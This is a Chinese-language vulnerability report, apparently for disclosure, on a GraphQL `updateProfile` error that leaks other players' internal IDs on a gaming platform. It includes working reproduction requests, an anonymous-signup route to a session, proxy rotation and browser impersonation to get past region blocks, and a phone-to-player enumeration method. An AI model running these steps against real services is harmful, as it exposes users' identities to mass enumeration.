## 结论
已认证玩家调用 mutation `updateProfile` 提交任意**已被占用**的手机号时，服务端在 400 错误体的 `extensions` 中回吐该号码归属【他人】玩家的内部对象：
`duplicate:{id:"84183821", brand:{id:8,type:"brand"}, type:"player"}` 与完整 `duplicates_list`，
并附带 rule 元数据（type=unique, name=phones, confirmed=false, enable_strong_check=false）与 element（含被提交的 phone）。
→ 只需知道一个手机号即可反查对应玩家内部 id / 品牌结构 → 批量用户枚举 + 跨玩家身份关联（无需该玩家任何凭据）。

## 前置条件
- 任一无特权玩家 PASETO 会话（Cookie: paseto=<...>; auth-token=<uuid>）
  可由匿名 REST 注册链获得：POST /api/promo/signup/json → GET /api/promo/auth/register/<token>?su=%2F
- 出口 IP 需在目标允许地区，否则 403 / 55B 地区封锁（属信道问题，不是目标拒绝）
- curl_cffi 0.17 chrome131 + 上游代理轮换出口

## 复现步骤
### 0) 会话自证（必做，区分 401 与业务 400）
```
POST /graphql
Content-Type: application/json
Cookie: paseto=<valid>; auth-token=<uuid>

{"query":"{depositMethods{__typename}}"}
```
→ 200 / 63B {"data":{"depositMethods":{"__typename":"DepositMethodsType"}}}
匿名同一查询 → 401 / 168B category=security（会话无效时的形状）

### 1) 漏洞本体
```
POST /graphql
Content-Type: application/json
Cookie: paseto=<valid>; auth-token=<uuid>

{"query":"mutation{updateProfile(updateProfile:{name:{firstName:\"Qa\",lastName:\"Probe\",patronymic:\"\"},address:{city:\"Testville\",countryId:\"276\",zipCode:\"00000\",street:\"1 Test St\"},dob:{dob:\"1990-01-01\"},gender:{gender:\"male\"},phone:{phone:\"+12025550123\",optOut:false}}){message}}"}
```
→ HTTP 400 / ~1821B，关键片段：
```
"errors":[{"message":"profile.rule.validation","path":["updateProfile"],
 "extensions":{"category":"GinApi","code":"profile.rule.validation",
  "0":{"service":"profile","code":"profile.element.not_unique",
   "data":{"rule":{"type":"unique","name":"phones","confirmed":false,"enable_strong_check":false},
           "element":{..., "phone":"+12025550123","primary":true},
           "duplicate":{"id":"84183821","brand":{"id":8,"name":"","type":"brand"},"type":"player"},
           "duplicates_list":[{"id":"84183821","brand":{"id":8,"type":"brand"},"type":"player"}]}}}}]
```
→ **他人玩家内部 id 直接可见**

### 2) 证明请求确实进入 resolver（排除 WAF/鉴权短路）
- 首轮缺字段版提交 → 400 / 798B，精确列出 `ProfileNameInput.patronymic` 等必填项（说明到了参数绑定层之后）
- 阴性/阳性旁路对照：`{payoutMethods{__typename}}` → 400/600B `player.limit.crossed`（另一条独立路径）

## 判据
- 400 且 extensions 内层 code = `profile.element.not_unique`，且 `duplicate.id` / `duplicates_list[].id` 回显非本次会话 uid ⇒ 跨玩家泄露成立
- 同一手机号重复提交回同样的 id（幂等）⇒ 可稳定做"手机号 → 玩家 id"映射
- 换个未占用手机号 → 200/成功或别的错误（无 duplicate 节点）⇒ 形成存在性 oracle

## 影响
- 批量用户枚举：手机号字典 → 内部 id + 品牌归属
- 跨玩家身份关联：结合其它信息面可定位具体玩家
- 品牌结构泄露：brand.id/type 暴露多品牌部署拓扑

## 失败/误判常见原因
- 没做步骤 0 的会话自证就把 401/403 当"漏洞不存在"
- 地区封锁 403/55B 会被误判为"接口不可用"——需换允许地区出口重试
- 只提交自己已绑定的手机号 → 走成功分支，看不到 duplicate 节点（必须用**他人已占用**的号码）
- 把 400 当失败：本面所有信息都在错误体里，400 才是命中